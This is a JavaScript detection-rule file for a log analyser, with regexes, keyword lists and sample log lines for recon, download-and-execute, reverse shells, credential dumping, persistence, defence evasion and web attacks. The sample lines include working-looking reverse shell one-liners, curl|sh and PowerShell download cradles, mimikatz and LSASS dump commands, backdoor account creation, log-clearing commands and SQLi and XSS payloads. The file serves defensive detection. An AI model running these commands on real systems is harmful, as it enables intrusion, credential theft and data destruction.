// Detection rules for the log analyser. Edit freely.
//
// Each rule:
//   id, category, severity ('critical' | 'high' | 'medium' | 'low'), description
//   re        Case-insensitive regex tested against the line (URL-decoded, whitespace collapsed).
//   keywords  Lower-case literal strings. The regex only runs on lines that contain at least
//             one keyword, which is what makes scanning millions of lines fast. Every possible
//             match of `re` MUST contain one of the keywords. Leave keywords out to test the
//             regex on every line (slow, but always correct).
//   scope     'request' = for web logs, test only the requested URL + query string
//             (ignores referer and user agent). Other log types use the whole line.
//   aggregate true = do not report single lines; count per source IP and report an IP only
//             once it reaches `threshold` (used for brute force).
//   ioc       true = pull URLs/domains out of matching lines for threat-intel lookups.
//   examples  Lines that must be detected. `npm test` checks every one.

export const thresholds = {
  bruteForce: 10, // failed logins from one IP (SSH, Windows 4625)
  webLoginFailures: 20, // 400/401/403 responses on login-like URLs from one IP
  ftpLoginFailures: 10, // FTP 530 responses to PASS from one IP
  notFoundFlood: 300, // 404 responses from one IP (directory / vulnerability scanning)
};

const INJECT_SEPARATORS = [';', '|', '`', '&&', '||', '$(', '\n'];
const INJECT_COMMANDS = [
  'cat', 'ls', 'id', 'pwd', 'uname', 'wget', 'curl', 'nc', 'ncat', 'bash', 'sh', 'ping',
  'nslookup', 'whoami', 'powershell', 'cmd', 'echo', 'sleep', 'ifconfig', 'ipconfig',
  'netstat', 'tasklist', 'systeminfo',
];
const injectKeywords = [];
for (const s of INJECT_SEPARATORS) {
  for (const c of INJECT_COMMANDS) injectKeywords.push(s + c, s + ' ' + c);
}

const SCANNER_TOOLS = [
  'sqlmap', 'nikto', 'nmap', 'masscan', 'zgrab', 'acunetix', 'nessus', 'openvas', 'nuclei',
  'wpscan', 'dirbuster', 'gobuster', 'dirsearch', 'feroxbuster', 'ffuf', 'wfuzz',
  'metasploit', 'meterpreter', 'havij', 'w3af', 'arachni', 'netsparker', 'appscan',
  'burpsuite', 'burp suite', 'zaproxy', 'owasp zap', 'fimap', 'commix', 'xsstrike',
  'cobaltstrike', 'cobalt strike', 'l9explore', 'l9tcpid', 'censysinspect', 'zmeu',
  'morfeus', 'jorgee', 'whatweb', 'qualys', 'joomscan', 'skipfish', 'webinspect', 'sqlninja',
];

const CRED_TOOLS = [
  'mimikatz', 'mimilib', 'sekurlsa', 'lsadump', 'lsass.dmp', 'ntds.dit', 'hashdump',
  'lazagne', 'rubeus', 'secretsdump', 'pwdump', 'gsecdump', 'kerberoast', 'asreproast',
  'dcsync', 'golden ticket', 'pass-the-hash', 'nanodump', 'pypykatz', 'hashcat', 'unshadow',
];

const LATERAL_TOOLS = [
  'psexec', 'psexesvc', 'paexec', 'wmiexec', 'smbexec', 'atexec', 'dcomexec', 'crackmapexec',
  'netexec', 'evil-winrm', 'bloodhound', 'sharphound', 'impacket', 'mimipenguin',
  'responder.py', 'ntlmrelayx', 'proxychains', 'enter-pssession', 'new-pssession',
];

const WEBSHELL_NAMES = [
  'c99', 'r57', 'b374k', 'wso', 'alfa', 'indoxploit', 'chopper', 'weevely', 'antsword',
  'behinder', 'godzilla', 'p0wny', 'shell', 'cmd', 'cmdasp', 'backdoor', '0byte', 'webshell',
  'aspxspy', 'aspspy', 'jspspy', 'phpspy', 'regeorg', 'neoregeorg',
];

const esc = (s) => s.replace(/[.*+?^${}()|[\]\\]/g, '\\$&');
const alt = (list) => list.map(esc).join('|');

export const rules = [
  // ───────────────────────────── Recon ─────────────────────────────
  {
    id: 'recon-nslookup',
    category: 'Recon',
    severity: 'high',
    description: 'nslookup command (DNS recon, or out-of-band test for command injection)',
    re: /\bnslookup\b/i,
    keywords: ['nslookup'],
    ioc: true,
    examples: [
      '2026-05-05 00:03:21 W3SVC61 10.0.0.1 GET /api/ping host=127.0.0.1;nslookup+abc.attacker.example 443 - 203.0.113.9 curl/8.0 - 200 0 0 100 100 5',
      'Nov 11 10:00:01 web1 bash[991]: nslookup internal-db.corp.local',
    ],
  },
  {
    id: 'oob-callback',
    category: 'Recon',
    severity: 'high',
    description: 'Out-of-band callback domain used to confirm blind vulnerabilities',
    re: /\boast\.(?:fun|live|site|online|pro|me)\b|oastify\.com|burpcollaborator\.net|interact\.sh|interactsh\.com|dnslog\.(?:cn|pw)|ceye\.io|webhook\.site|requestbin|pipedream\.net|canarytokens/i,
    keywords: ['oast.', 'oastify', 'burpcollaborator', 'interact.sh', 'interactsh', 'dnslog.', 'ceye.io', 'webhook.site', 'requestbin', 'pipedream.net', 'canarytokens'],
    ioc: true,
    examples: ['203.0.113.5 - - [08/Nov/2026:02:30:04 +0800] "GET /?x=${jndi:ldap://c8f.oast.fun/a} HTTP/1.1" 404 10 "-" "-"'],
  },
  {
    id: 'recon-unix',
    category: 'Recon',
    severity: 'high',
    description: 'Unix system discovery command or read of /etc/passwd-style files',
    re: /\bwhoami\b|\buname -[amrsv]|\/etc\/(?:passwd|shadow|group|hosts)\b|\bid;|\bifconfig\b|\bcat \/(?:etc|proc|var|root|home)\//i,
    keywords: ['whoami', 'uname -', '/etc/passwd', '/etc/shadow', '/etc/group', '/etc/hosts', 'id;', 'ifconfig', 'cat /'],
    examples: [
      '198.51.100.7 - - [08/Nov/2026:02:30:04 +0800] "GET /download?file=../../../../etc/passwd HTTP/1.1" 200 1532 "-" "Mozilla/5.0"',
      '2026-05-05 00:03:21 W3SVC61 10.0.0.1 GET /run.aspx c=whoami 443 - 203.0.113.9 Mozilla/5.0 - 200 0 0 100 100 5',
    ],
  },
  {
    id: 'recon-windows',
    category: 'Recon',
    severity: 'medium',
    description: 'Windows account, network or host discovery command',
    re: /\bnet1? (?:user|localgroup|group|view|share|accounts)\b|\bipconfig ?\/all|\bsysteminfo\b|\btasklist\b|\bquser\b|\bnltest\b|\barp -a\b|\bnetstat -[anob]+\b|\bquery user\b|\bwmic (?:os|qfe|useraccount|process)\b|\bdsquery\b|\bget-ad(?:user|computer|group)/i,
    keywords: ['net user', 'net localgroup', 'net group', 'net view', 'net share', 'net accounts', 'net1 ', 'ipconfig', 'systeminfo', 'tasklist', 'quser', 'nltest', 'arp -a', 'netstat -', 'query user', 'wmic ', 'dsquery', 'get-ad'],
    examples: ['2026-11-01T03:14:07 HOST1 cmd.exe: net localgroup administrators', 'C:\\> ipconfig /all'],
  },
  {
    id: 'scanner-tool',
    category: 'Hacking tools',
    severity: 'medium',
    description: 'Name of a known scanning or exploitation tool',
    // "hydra" alone is a common product word (Hydra Cool, Hydra Glow), so only its tool forms count.
    re: new RegExp(`\\b(?:${alt(SCANNER_TOOLS)})\\b|\\(hydra\\)|\\bthc-hydra\\b`, 'i'),
    keywords: [...SCANNER_TOOLS, '(hydra)', 'thc-hydra'],
    examples: [
      '203.0.113.5 - - [08/Nov/2026:02:30:04 +0800] "GET /index.php?id=1 HTTP/1.1" 200 512 "-" "sqlmap/1.8.4#stable (https://sqlmap.org)"',
      '2026-05-05 00:03:21 W3SVC61 10.0.0.1 GET / - 443 - 203.0.113.9 Mozilla/5.0+(compatible;+Nmap+Scripting+Engine;+https://nmap.org/book/nse.html) - 200 0 0 100 100 5',
    ],
  },
  {
    id: 'keyword-hack',
    category: 'Hacking tools',
    severity: 'low',
    description: 'Hacking-related keyword (hack, pwned, defaced, r00t)',
    re: /\bhack(?:ed|er|ers|ing|tool)?\b|\bh4ck|\bpwn(?:ed|3d)\b|\bdefaced?\b|\br00t\b|\b0wn(?:ed|3d)\b/i,
    keywords: ['hack', 'h4ck', 'pwn', 'deface', 'r00t', '0wn'],
    examples: ['203.0.113.5 - - [08/Nov/2026:02:30:04 +0800] "GET /hacked.html HTTP/1.1" 200 90 "-" "-"', 'Hacked by r00t team'],
  },

  // ─────────────────────── Download and execute ───────────────────────
  {
    id: 'dl-certutil',
    category: 'Download & execute',
    severity: 'high',
    description: 'certutil used to download or decode a file',
    re: /\bcertutil(?:\.exe)?\b.*-(?:urlcache|decode|encode|decodehex)\b/i,
    keywords: ['certutil'],
    ioc: true,
    examples: ['cmd.exe /c certutil -urlcache -split -f http://198.51.100.20/a.exe C:\\Users\\Public\\a.exe'],
  },
  {
    id: 'ps-encoded',
    category: 'Download & execute',
    severity: 'critical',
    description: 'PowerShell launched with an encoded (base64) command',
    re: /\bpowershell(?:\.exe)?\b.*\s-(?:e|ec|en|enc|enco|encod|encode|encodedcommand)\s+[a-z0-9+/=]{16,}/i,
    keywords: ['powershell'],
    examples: ['powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA'],
  },
  {
    id: 'ps-suspicious',
    category: 'Download & execute',
    severity: 'high',
    description: 'PowerShell download cradle, bypass flag or offensive module',
    re: /\.download(?:string|file|data) ?\(|\b(?:invoke-webrequest|invoke-restmethod|invoke-expression|frombase64string|net\.webclient|start-bitstransfer|invoke-mimikatz|invoke-shellcode|invoke-obfuscation|powersploit|powerview|amsiutils|amsiinitfailed)\b|-windowstyle hidden|-w hidden|-executionpolicy bypass|-ep bypass|-exec bypass|\biex ?\(|\bpowershell(?:\.exe)? -/i,
    keywords: ['downloadstring', 'downloadfile', 'downloaddata', 'invoke-webrequest', 'invoke-restmethod', 'invoke-expression', 'frombase64string', 'net.webclient', 'start-bitstransfer', 'invoke-mimikatz', 'invoke-shellcode', 'invoke-obfuscation', 'powersploit', 'powerview', 'amsiutils', 'amsiinitfailed', '-windowstyle hidden', '-w hidden', '-executionpolicy bypass', '-ep bypass', '-exec bypass', 'iex', 'powershell'],
    ioc: true,
    examples: ["IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.20/p.ps1')"],
  },
  {
    id: 'dl-pipe-shell',
    category: 'Download & execute',
    severity: 'critical',
    description: 'curl or wget output piped straight into a shell',
    re: /\b(?:curl|wget)\b[^|\n]{0,300}\| ?(?:ba|z|da|k)?sh\b/i,
    keywords: ['curl', 'wget'],
    ioc: true,
    examples: ['203.0.113.5 - - [08/Nov/2026:02:30:04 +0800] "GET /cgi-bin/x?c=curl+http://198.51.100.20/x.sh|sh HTTP/1.1" 404 10 "-" "-"'],
  },
  {
    id: 'dl-command',
    category: 'Download & execute',
    severity: 'high',
    description: 'Download or living-off-the-land execution command',
    re: /\b(?:curl|wget|fetch|tftp|lwp-download|lwp-request) (?:-\S+ )*(?:https?|ftp|tftp):\/\/|\bbitsadmin\b.*\/transfer|\bmshta(?:\.exe)? \S|\bregsvr32\b.*(?:\/i:|scrobj)|\brundll32(?:\.exe)?\b.*(?:javascript:|comsvcs|,#\d)|\bwmic\b.*process call create|\bwscript\.shell\b|\bmsiexec\b.*\/i ?https?:|\bcertreq\b.*-post|\bchmod (?:\+x|777|755) \S|\btftp -i\b/i,
    keywords: ['curl ', 'wget ', 'fetch ', 'tftp ', 'lwp-', 'bitsadmin', 'mshta', 'regsvr32', 'rundll32', 'wmic', 'wscript.shell', 'msiexec', 'certreq', 'chmod '],
    ioc: true,
    examples: [
      '2026-05-05 00:03:21 W3SVC61 10.0.0.1 GET /api/x cmd=wget+http://198.51.100.20/bot;chmod+777+bot 443 - 203.0.113.9 - - 200 0 0 100 100 5',
      'mshta.exe http://198.51.100.20/a.hta',
    ],
  },
  {
    id: 'reverse-shell',
    category: 'Reverse shell',
    severity: 'critical',
    description: 'Reverse shell or bind shell one-liner',
    re: /\bsh -i\b|\/dev\/(?:tcp|udp)\/|\bnc(?:at)?(?:\.exe)? (?:-\w+ )*-\w*e\b|\bnc(?:at)? -\w*l\w*\b|\bmkfifo |\bsocat\b.*\bexec:|\bpython[23]? -c \S*import (?:socket|pty|os|subprocess)|\bperl -(?:e|mio)\b.*socket|\bphp -r\b.*fsockopen|pty\.spawn|0<&196|\bfsockopen ?\(|\bmsfvenom\b/i,
    keywords: ['sh -i', '/dev/tcp/', '/dev/udp/', 'nc ', 'ncat ', 'nc.exe ', 'ncat.exe ', 'mkfifo ', 'socat', 'python -c', 'python2 -c', 'python3 -c', 'perl -', 'php -r', 'pty.spawn', '0<&196', 'fsockopen', 'msfvenom'],
    examples: [
      'bash -i >& /dev/tcp/198.51.100.20/4444 0>&1',
      '203.0.113.5 - - [08/Nov/2026:02:30:04 +0800] "GET /shell?c=nc%20-e%20/bin/sh%20198.51.100.20%204444 HTTP/1.1" 200 0 "-" "-"',
    ],
  },

  // ───────────────────────── Credential theft ─────────────────────────
  {
    id: 'cred-theft',
    category: 'Credential theft',
    severity: 'critical',
    description: 'Credential dumping tool or technique',
    re: new RegExp(
      `\\b(?:${alt(CRED_TOOLS)})\\b|kerberos::|privilege::debug|\\bprocdump(?:64)?(?:\\.exe)?\\b.*\\blsass|\\bcomsvcs(?:\\.dll)?\\b.*minidump|\\breg(?:\\.exe)? save hk(?:lm|ey_local_machine)\\\\(?:sam|system|security)|\\\\config\\\\(?:sam|security)\\b|\\/etc\\/shadow\\b|\\bjohn --`,
      'i',
    ),
    keywords: [...CRED_TOOLS, 'kerberos::', 'privilege::debug', 'procdump', 'comsvcs', 'reg save', 'reg.exe save', '\\config\\sam', '\\config\\security', '/etc/shadow', 'john --'],
    examples: ['mimikatz.exe "privilege::debug" "sekurlsa::logonpasswords" exit', 'rundll32.exe C:\\windows\\System32\\comsvcs.dll, MiniDump 624 C:\\temp\\l.dmp full'],
  },
  {
    id: 'sensitive-file',
    category: 'Sensitive file access',
    severity: 'medium',
    scope: 'request',
    description: 'Request for a secret, config, backup or source-control file',
    re: /\/\.env(?:\.[\w.-]+)?(?=[\s?"']|$)|\/\.git\/|\/\.svn\/|\/\.hg\/|\/\.aws\/|\/\.ssh\/|\bid_[rd]sa\b|\bauthorized_keys\b|\/\.htpasswd|\/\.htaccess|\/\.bash_history|\/\.ds_store|\bwp-config\.php|\/web\.config\b|\bappsettings(?:\.\w+)?\.json|\/proc\/self\/environ|\bphpinfo\b|\/(?:backup|dump|database|db|site|wwwroot|data)\.(?:zip|rar|tar|tar\.gz|tgz|7z|sql|bak)\b|\.(?:sql|bak|old|swp|mdf|ldf)(?=[\s?"']|$)|\/\.vscode\/|\/\.idea\/|\/docker-compose\.ya?ml|\/\.dockerenv|\/\.npmrc|\.kube\/config|\/credentials(?:\.json|\.xml)?(?=[\s?"']|$)|\/server-status\b|\/elmah\.axd|\/trace\.axd/i,
    keywords: ['/.env', '/.git/', '/.svn/', '/.hg/', '/.aws/', '/.ssh/', 'id_rsa', 'id_dsa', 'authorized_keys', '.htpasswd', '.htaccess', '.bash_history', '.ds_store', 'wp-config.php', '/web.config', 'appsettings', '/proc/self/environ', 'phpinfo', '/backup.', '/dump.', '/database.', '/db.', '/site.', '/wwwroot.', '/data.', '.sql', '.bak', '.old', '.swp', '.mdf', '.ldf', '/.vscode/', '/.idea/', '/docker-compose', '.dockerenv', '.npmrc', '.kube/config', '/credentials', '/server-status', 'elmah.axd', 'trace.axd'],
    examples: [
      '203.0.113.5 - - [08/Nov/2026:02:30:04 +0800] "GET /.env HTTP/1.1" 404 10 "-" "-"',
      '2026-05-05 00:03:21 W3SVC61 10.0.0.1 GET /.git/config - 443 - 203.0.113.9 - - 404 0 0 100 100 5',
    ],
  },

  // ─────────────────────────── Persistence ───────────────────────────
  {
    id: 'persistence',
    category: 'Persistence',
    severity: 'high',
    description: 'Scheduled task, service, Run key, cron or account creation',
    re: /\bschtasks(?:\.exe)?\b.*\/create|\breg(?:\.exe)? add\b.*\\run(?:once)?\b|\\currentversion\\run(?:once)?\b|\bsc(?:\.exe)? (?:\\\\\S+ )?(?:create|config) \S+.*binpath|\bnew-service\b|\bnew-scheduledtask|\bregister-scheduledtask|\bcrontab -[el]\b|\/etc\/cron|\/etc\/rc\.local|\/etc\/sudoers|\/etc\/ld\.so\.preload|\bnet1? user \S+ \S+ \/add|\bnet1? localgroup \S+ \S+ \/add|\buseradd |\badduser |\busermod -\w*g|\bchmod (?:u\+s|\+s|[2467][0-7]{3}) |\bstartup\\[^\\\s]+\.(?:exe|bat|vbs|lnk|ps1)|\\image file execution options\\|\bsystemctl enable /i,
    keywords: ['schtasks', 'reg add', 'reg.exe add', 'currentversion\\run', 'sc create', 'sc config', 'sc.exe ', 'sc \\\\', 'new-service', 'new-scheduledtask', 'register-scheduledtask', 'crontab -', '/etc/cron', '/etc/rc.local', '/etc/sudoers', '/etc/ld.so.preload', 'net user', 'net1 user', 'net localgroup', 'net1 localgroup', 'useradd ', 'adduser ', 'usermod -', 'chmod ', 'startup\\', 'image file execution options', 'systemctl enable'],
    examples: ['schtasks /create /tn Updater /tr C:\\Users\\Public\\a.exe /sc minute /mo 5', 'net user backdoor P@ssw0rd123 /add'],
  },

  // ───────────────────────── Lateral movement ─────────────────────────
  {
    id: 'lateral-movement',
    category: 'Lateral movement',
    severity: 'high',
    description: 'Remote execution, tunnelling or admin-share access',
    re: new RegExp(
      `\\b(?:${alt(LATERAL_TOOLS)})|\\binvoke-command\\b.*-computername|\\bwinrs -r:|\\bwmic \\/node:|\\bplink(?:\\.exe)?\\b.* -r |\\bngrok (?:tcp|http|start)\\b|\\bssh (?:-\\w+ )*-r \\d|\\bchisel (?:client|server)\\b|\\bnet use \\\\\\\\|\\\\\\\\[\\w.-]+\\\\(?:admin|c|ipc)\\$`,
      'i',
    ),
    keywords: [...LATERAL_TOOLS, 'invoke-command', 'winrs -r:', 'wmic /node:', 'plink', 'ngrok ', 'ssh -', 'chisel ', 'net use', '\\admin$', '\\c$', '\\ipc$'],
    examples: ['PsExec64.exe \\\\10.0.0.12 -u admin -p x cmd.exe', 'net use \\\\10.0.0.12\\C$ /user:corp\\admin'],
  },

  // ───────────────────────── Defence evasion ─────────────────────────
  {
    id: 'defense-evasion',
    category: 'Defence evasion',
    severity: 'critical',
    description: 'Log clearing, security tool tampering or shadow-copy deletion',
    re: /\bwevtutil(?:\.exe)? (?:cl|clear-log)\b|\bclear-eventlog\b|\bremove-eventlog\b|audit log was cleared|\bhistory -c\b|\bunset histfile|\bhistsize=0|\brm (?:-\w+ )*\/var\/log|\bshred -|\bset-mppreference\b.*-disable|\badd-mppreference\b.*-exclusion|\bnetsh (?:advfirewall|firewall) set\b.*(?:off|disable)|\bvssadmin(?:\.exe)? delete shadows|\bwbadmin delete|\bbcdedit\b.*recoveryenabled no|\bfsutil usn deletejournal|\btimestomp\b|\bsetenforce 0|\bauditpol \/clear|\bwmic shadowcopy delete|\bsc stop (?:windefend|sense|wscsvc)|\btaskkill\b.*(?:msmpeng|defender)|\bdel .*\\winevt\\logs/i,
    keywords: ['wevtutil', 'clear-eventlog', 'remove-eventlog', 'audit log was cleared', 'history -c', 'unset histfile', 'histsize=0', '/var/log', 'shred -', 'set-mppreference', 'add-mppreference', 'netsh ', 'vssadmin', 'wbadmin', 'bcdedit', 'fsutil', 'timestomp', 'setenforce', 'auditpol', 'wmic shadowcopy', 'sc stop', 'taskkill', 'winevt\\logs'],
    examples: ['wevtutil cl Security', 'vssadmin delete shadows /all /quiet'],
  },

  // ─────────────────────────── Web attacks ───────────────────────────
  {
    id: 'sqli',
    category: 'Web attack',
    severity: 'high',
    description: 'SQL injection payload',
    re: /\bunion\b[\s/*()]+(?:all[\s/*()]+)?select\b|information_schema|\b(?:sysobjects|syscolumns|sqlite_master|pg_catalog)\b|\b(?:or|and) ['"(]?\d+['")]? ?(?:=|like|<|>) ?['"(]?\d+|['"] ?(?:or|and) ?['"]?\w*['"]? ?= ?['"]|\bwaitfor delay\b|\bsleep ?\( ?\d|\bbenchmark ?\( ?\d|\bpg_sleep ?\(|\bxp_cmdshell\b|\bsp_(?:configure|oacreate|executesql)\b|\b(?:extractvalue|updatexml|load_file) ?\(|\binto (?:out|dump)file\b|; ?(?:drop|truncate|alter) table\b|@@version|\bchar ?\( ?\d+ ?(?:, ?\d+ ?){2,}\)|['"] ?;? ?--(?:\s|$)|\bdeclare @\w+|\bcast ?\(.{1,40}\bas (?:n?varchar|int)|\bconvert ?\( ?int ?,|\border by \d{1,3} ?(?:--|#|\/\*)|\/\*!\d{5}/i,
    keywords: ['union', 'select', 'information_schema', 'sysobjects', 'syscolumns', 'sqlite_master', 'pg_catalog', 'or ', 'and ', "'or", "' or", '"or', '" or', "'and", "' and", '"and', '" and', 'waitfor', 'sleep', 'benchmark', 'pg_sleep', 'xp_cmdshell', 'sp_configure', 'sp_oacreate', 'sp_executesql', 'extractvalue', 'updatexml', 'load_file', 'outfile', 'dumpfile', 'drop table', 'truncate table', 'alter table', '@@version', 'char', "'--", "' --", "';", "' ;", '"--', '" --', '";', 'declare @', 'cast', 'convert', 'order by', '/*!'],
    examples: [
      '2026-05-05 00:03:21 W3SVC61 10.0.0.1 GET /products.aspx id=1+UNION+SELECT+username,password+FROM+users-- 443 - 203.0.113.9 Mozilla/5.0 - 200 0 0 100 100 5',
      "203.0.113.5 - - [08/Nov/2026:02:30:04 +0800] \"GET /login?user=admin%27%20OR%20%271%27=%271 HTTP/1.1\" 200 512 \"-\" \"-\"",
      '203.0.113.5 - - [08/Nov/2026:02:30:04 +0800] "GET /item?id=1;WAITFOR%20DELAY%20%270:0:5%27 HTTP/1.1" 200 512 "-" "-"',
    ],
  },
  {
    id: 'sqli-select',
    category: 'Web attack',
    severity: 'high',
    webOnly: true, // application logs print their own SQL, so a bare SELECT ... FROM only counts inside a web request
    description: 'SQL SELECT statement inside a web request',
    re: /\bselect\b.{1,100}\bfrom\b/i,
    keywords: ['select'],
    examples: ['203.0.113.5 - - [08/Nov/2026:02:30:04 +0800] "GET /item?id=(select%20password%20from%20users%20limit%201) HTTP/1.1" 200 512 "-" "-"'],
  },
  {
    id: 'xss',
    // Whole HTML pages that an application logged (error pages, Cloudflare challenges) are not XSS payloads.
    skipIf: /<!doctype html|<html[\s>]|<\/head>|<\/body>|cdn-cgi\/|cloudflareinsights/i,
    category: 'Web attack',
    severity: 'medium',
    description: 'Cross-site scripting payload',
    re: /<script\b|<\/script>|\bjavascript: ?[\w(]|\bon(?:error|load|mouseover|focus|click|toggle|start|pointerenter|animationstart) ?= ?['"]?\w|<iframe\b|<(?:img|svg|body|embed|object|video|audio|details|marquee)\b[^>]{0,200}(?:\bon\w+ ?=|src ?= ?['"]?(?:javascript|data):)|\bdocument\.(?:cookie|domain|location|write)\b|\b(?:alert|prompt|confirm) ?\( ?(?:\d|['"`]|document|window|xss)|string\.fromcharcode|\bsrcdoc ?=|&#x?0*(?:3c|60);?script/i,
    keywords: ['<script', '</script', 'javascript:', 'onerror', 'onload', 'onmouseover', 'onfocus', 'onclick', 'ontoggle', 'onstart', 'onpointerenter', 'onanimationstart', '<iframe', '<img', '<svg', '<body', '<embed', '<object', '<video', '<audio', '<details', '<marquee', 'document.', 'alert', 'prompt', 'confirm', 'fromcharcode', 'srcdoc', '&#'],
    examples: ['203.0.113.5 - - [08/Nov/2026:02:30:04 +0800] "GET /search?q=%3Cscript%3Ealert(1)%3C/script%3E HTTP/1.1" 200 512 "-" "-"'],
  },
  {
    id: 'path-traversal',
    category: 'Web attack',
    severity: 'high',
    description: 'Path traversal or local/remote file inclusion',
    re: /(?:\.\.[/\\]){2,}|\.\.[/\\]+(?:etc|windows|winnt|proc|boot\.ini|web\.config|inetpub)\b|[/\\](?:windows|winnt)[/\\]+(?:win\.ini|system32[/\\]+(?:cmd\.exe|drivers[/\\]+etc[/\\]+hosts|config[/\\]+sam))|\bboot\.ini\b|\/proc\/self\/|%00|\bphp:\/\/(?:filter|input)|\bfile:\/\/\/|\b(?:expect|zip|phar|glob):\/\/|\bdata:\/\/text|\.\.;\/|%2e%2e[%/\\]|\.\.%2f|\.\.%5c|%c0%af|%252e/i,
    keywords: ['../', '..\\', 'win.ini', 'system32', 'boot.ini', '/proc/self/', '%00', 'php://', 'file:///', 'expect://', 'zip://', 'phar://', 'glob://', 'data://text', '..;/', '%2e%2e', '..%2f', '..%5c', '%c0%af', '%252e'],
    examples: [
      '203.0.113.5 - - [08/Nov/2026:02:30:04 +0800] "GET /view?page=..%2f..%2f..%2fwindows%2fwin.ini HTTP/1.1" 200 512 "-" "-"',
      '2026-05-05 00:03:21 W3SVC61 10.0.0.1 GET /download file=../../../../web.config 443 - 203.0.113.9 - - 200 0 0 100 100 5',
    ],
  },
  {
    id: 'cmd-injection',
    category: 'Web attack',
    severity: 'high',
    description: 'OS command or code injection payload',
    re: new RegExp(
      // A backtick only counts when it wraps a command with arguments: MySQL also writes `id`, `type` and so on.
      `\`(?:${INJECT_COMMANDS.join('|')}) [^\`\\n]{1,100}\`|(?:[;|\\n]|&&|\\$\\() ?(?:${INJECT_COMMANDS.join('|')})\\b(?![\\w=.\\-/:])|\\bcmd(?:\\.exe)? \\/[ck] |\\bcmd\\.exe\\b|\\/bin\\/(?:ba|da|z|k)?sh\\b|\\$\\{ifs\\}|\\$ifs\\b|\\b(?:system|passthru|shell_exec|popen|proc_open|pcntl_exec) ?\\(|\\beval ?\\( ?(?:base64_decode|gzinflate|str_rot13|\\$_)|\\bbase64_decode ?\\(|\\bassert ?\\( ?\\$_|\\bgetruntime\\(\\)\\.exec|\\bprocessbuilder\\b|\\bjava\\.lang\\.runtime\\b|\\bos\\.(?:system|popen) ?\\(|\\bsubprocess\\.(?:popen|call|run|check_output)\\b|\\bchild_process\\b|\\bsystem\\.diagnostics\\.process\\b`,
      'i',
    ),
    keywords: [...injectKeywords, 'cmd /c', 'cmd /k', 'cmd.exe', '/bin/sh', '/bin/bash', '/bin/dash', '/bin/zsh', '/bin/ksh', '${ifs}', '$ifs', 'system', 'passthru', 'shell_exec', 'popen', 'proc_open', 'pcntl_exec', 'eval', 'base64_decode', 'assert', 'getruntime', 'processbuilder', 'java.lang.runtime', 'os.system', 'os.popen', 'subprocess.', 'child_process'],
    ioc: true,
    examples: [
      '2026-05-05 00:03:21 W3SVC61 10.0.0.1 GET /api/ping host=127.0.0.1;cat+/etc/hosts 443 - 203.0.113.9 - - 200 0 0 100 100 5',
      '203.0.113.5 - - [08/Nov/2026:02:30:04 +0800] "GET /x.php?c=system(%27id%27) HTTP/1.1" 200 5 "-" "-"',
    ],
  },
  {
    id: 'webshell',
    category: 'Web shell',
    severity: 'critical',
    description: 'Known web shell file name or web shell code',
    re: new RegExp(
      `\\b(?:${alt(WEBSHELL_NAMES)})\\d*\\.(?:php\\d?|phtml|phar|aspx?|ashx|asmx|jspx?|cfm)\\b|eval-stdin\\.php|\\$_(?:get|post|request|cookie|server|files)\\b|<\\?php|<%@? ?(?:page|eval|execute)\\b|\\.(?:php\\d?|aspx?|jsp)[;.](?:jpe?g|png|gif|txt|pdf)\\b|[^\\s/]*(?:shell|backdoor)[^\\s/]*\\.(?:php\\d?|aspx?|ashx|jspx?)\\b`,
      'i',
    ),
    keywords: [...WEBSHELL_NAMES, 'eval-stdin', '$_get', '$_post', '$_request', '$_cookie', '$_server', '$_files', '<?php', '<%', '.php;', '.php.', '.php5.', '.asp;', '.asp.', '.aspx;', '.aspx.', '.jsp;', '.jsp.'],
    examples: [
      '2026-05-05 00:03:21 W3SVC61 10.0.0.1 POST /uploads/cmd.aspx - 443 - 203.0.113.9 Mozilla/5.0 - 200 0 0 100 100 5',
      '203.0.113.5 - - [08/Nov/2026:02:30:04 +0800] "POST /images/c99.php HTTP/1.1" 200 5 "-" "-"',
    ],
  },
  {
    id: 'webshell-param',
    category: 'Web shell',
    severity: 'medium',
    scope: 'request',
    description: 'Script requested with a command-style parameter (cmd=, exec=, shell=)',
    re: /\.(?:php\d?|phtml|aspx?|ashx|jspx?|cgi)\?(?:[^\s"]*&)?(?:cmd|exec|command|shell|execute)=/i,
    keywords: ['cmd=', 'exec=', 'command=', 'shell=', 'execute='],
    examples: ['203.0.113.5 - - [08/Nov/2026:02:30:04 +0800] "GET /about.php?cmd=dir HTTP/1.1" 200 5 "-" "-"'],
  },
  {
    id: 'script-in-upload-dir',
    category: 'Web shell',
    severity: 'high',
    scope: 'request',
    description: 'Server-side script requested from an upload, image or temp folder',
    re: /\/(?:uploads?|uploaded|files|images|img|media|temp|tmp|userfiles|attachments?|documents|avatars?)\/[^\s?]*\.(?:php\d?|phtml|phar|aspx?|ashx|asmx|jspx?|cer|asa|cdx)(?=[\s?;]|$)/i,
    keywords: ['/upload', '/files/', '/images/', '/img/', '/media/', '/temp/', '/tmp/', '/userfiles/', '/attachment', '/documents/', '/avatar'],
    examples: ['2026-05-05 00:03:21 W3SVC61 10.0.0.1 GET /Uploads/2026/x1.aspx - 443 - 203.0.113.9 Mozilla/5.0 - 200 0 0 100 100 5'],
  },
  {
    id: 'known-exploit',
    category: 'Web attack',
    severity: 'high',
    description: 'Signature of a known exploit (Log4Shell, Shellshock, ProxyShell, Spring, Telerik and others)',
    re: /\$\{[^}]{0,60}(?:jndi|lower:|upper:|env:|sys:|java:|::-)|\bjndi:(?:ldaps?|rmi|dns|iiop|http|nis|corba)|\(\) ?\{ ?[:;]|\/cgi-bin\/(?:\.\.|\.%2e|%2e)|\/autodiscover\/autodiscover\.json|\bproxy(?:shell|logon|notshell)\b|\/_ignition\/execute-solution|\/actuator\/(?:env|gateway|heapdump|jolokia|shutdown|loggers)|\/solr\/admin\/|%\{\(?#|\bognl\b|class\.module\.classloader|\/vendor\/phpunit\/|telerik\.web\.ui\.dialoghandler|telerik\.web\.ui\.webresource\.axd[? 